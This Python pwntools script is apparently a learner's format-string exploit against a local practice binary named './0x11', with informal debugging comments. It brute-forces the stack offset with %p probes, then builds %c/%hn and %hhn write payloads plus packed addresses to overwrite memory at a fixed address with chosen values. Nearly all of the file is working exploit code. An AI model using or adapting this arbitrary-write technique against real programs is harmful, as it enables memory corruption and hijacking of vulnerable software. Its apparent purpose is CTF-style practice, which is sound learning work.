#just documenting problem i didn;t notice 
#The payload started to changing the value of the target but it was very strange at start , its no what i typed ...abs
#tearns out i am adding the padding first which is macking the '%Nc' type more numbers 

from pwn import *

address = 0x404030
padding = 96
padding_start = 96

context.log_level = 'error'  
let_list = {}
strint = int(input("[*] string or integer ? Type [1: for string | 2: for integer]"))
leftof_int = 0
if (strint == 2):
    word = int(input("[*] Enter the number: "))

    leftof_int = word % 65535
    print(f"Your Word {word} | {leftof_int}")
    for i in range(0,20):

        if (word >= 65535):
            let_list[i] = 65535
            print(f"[----] {i} | {let_list}")
            word -= 65535
        elif leftof_int != 0 :
            let_list[i] = leftof_int

            break

    
print(let_list)

'''#left of the 255s idk the word for it 
    leftof_int = int(strint) % 255
    for i in range (1,30):
        if (int(strint)  - leftof_int) == 0:
            break

        rand_char += 255

    for i,ch in enumerate(word):
             
        let_list[i] = int(ch)
else:
    word = input("[*] Type the word or number: ")

#Converting
    for i,ch in enumerate(word):
        let_list[i] = ord(ch)'''



    # tring to save teh index


let_listx = let_list.copy()



#def sorter:
#sort it by smallest
temp_let = {}
for i in let_list:
    for a in let_list:
        if (a+1 == len(let_list)):
                break
        if (let_list[a] > let_list[a+1]):
            temp_let[a] =  let_list[a]
            let_list[a] =  let_list[a+1]
            let_list[a+1] = temp_let[a]
#end            


#Sending The Payload
def sender(payload):
        p = process("./0x11")
        p.sendline(payload)
        return p.recvall().decode()
#end

print("="*30 +"[Just a sec]"+ "="* 30)

#Calculatig and funding the offset 
enum_start = 6
def enum(pading):

    pay = ""
    for i in range(enum_start,20):
        pay += f"%{i}$p " 
        
    pay = pay.encode() 
    print(f"WTF LEn of pay:{len(pay)} | PAdding  {pading}")

    pay = b"B" * (pading - len(pay)) + pay + b"A" *8 
    #print(f"WTF :{len(pay)}")

    print(f"[+]_Pay_ Length : {len(pay)}")
    print(f"[+]_P_ Length : {len(pay)}")
    print(pay)
    hunt_recv = sender(pay)
    '''with open("test","wb") as bobo:
        bobo.write(pay)'''


    hunt_split = hunt_recv.split("0x")
    return hunt_split 
#end




#filtering the output
def hunting(padding):

    hunt_split = enum(padding)
    for i,val in enumerate(hunt_split):
        if ("4141414141414141" in  val ):
            print(f"Location  found at pos : {i} | {val}")   
            
            return padding , i

    if padding < (padding_start + 64):   
        return hunting(padding + 1)
    return None
#end

#Another enum fun
def plus(padplux):
    for i,val in enumerate(hunting(padplux)):
        res[i] = val
    print(f"[++++] FOUND payload length: {res[0]}   | And offset is : {res[1]+enum_start -1 }")


#making the payload
def pay(pos):
    global leftof_int     
    leftof_int2 = 0

    pay = ""
    c_index = let_list[0]
    b = 0
    #if the charcter dublicated in the list this will stop it
    #Notice didnt stop  idk why
    used_indices = set()  
    ## Why i cant access leftof_int
    if(strint == 2):
        print(f"Left of :{leftof_int}")
        for i,ch in enumerate(let_list.values()):
            print(f"I am lefing {let_list}")

            if i == 0 and leftof_int != 0:
                pay += f"%{leftof_int}c%{pos+i}$hn"
                
            else:       
                if leftof_int == 0 :
                    pay += f"%{65535}c%{pos+i}$hn"   
                    leftof_int2 = 65535
                     
                elif leftof_int != 65535 and leftof_int2 != 65535 : 
                    pay += f"%{65535 - leftof_int}c%{pos+i}$hn"    
                    leftof_int2 = 65535
                else:
                    pay += f"%{pos+b}$hn"   
                    continue     
        return pay.encode()

       
    for i,ch in enumerate(let_list.values()):
        for b,bh in enumerate(let_listx.values()):
            if (b in used_indices ):
                continue

            '''if(bh == let_list[i] ):
                #i wasted like an half hour debuging what causing the dublication 
                #but i added "==" instaed of = here  :)
                dup_stopper = 1'''
            if bh == let_list[i]:
                used_indices.add(b)
                if i == 0 :
                    pay += f"%{let_list[i]}c%{pos+b}$hhn"
                else:
                    #i got error because i am tring to sub 2 strings when chosing integer
                    # i think ord fun is storing as int so i added int() to my variable
                    #print(f"ch = {type(ch)}  | c_index = {type(c_index)}")
                    if (ch - c_index) == 0:

                        delta = ch - c_index 
                        pay += f"%{pos +b}$hhn"
                        c_index += delta
                        continue
                    #print(f"Pos: {pos} | B : {b}")
                    delta = ch - c_index 
                    pay += f"%{ch - c_index}c%{pos+b}$hhn"
                    c_index += delta
                #print(f"FOFOFOFOOFO : {pay}")
                break
            
    return pay.encode()



def pay_mak(pos):
    payload = pay(pos)


    if (len(payload) > padding):
        plus(len(payload))
        #this was causing the problems 
        # just reverse payload before A
    payload =  payload + b"A"*(res[0] - len(payload)) 

    for i in let_list:
        payload +=  p64(address + i)
    


    print("[+]Sending the payload")
    print(let_listx)
    print("="*80)
    print(payload)
    print("="*80)
    with open("test","wb") as bobo:
        bobo.write(payload)
    p = process("./0x11")
    p.sendline(payload)
    print(f"Printing the reciev")
    print(p.recvall())
    #print(sender(payload))
    

res = {}
plus(padding)

#print(f"res {res[1]+enum_start - 1}  its type: ")
pay_mak(res[1]+enum_start - 1)
pay(res[1]+enum_start -1)
#sleep(3)
print("="*40)

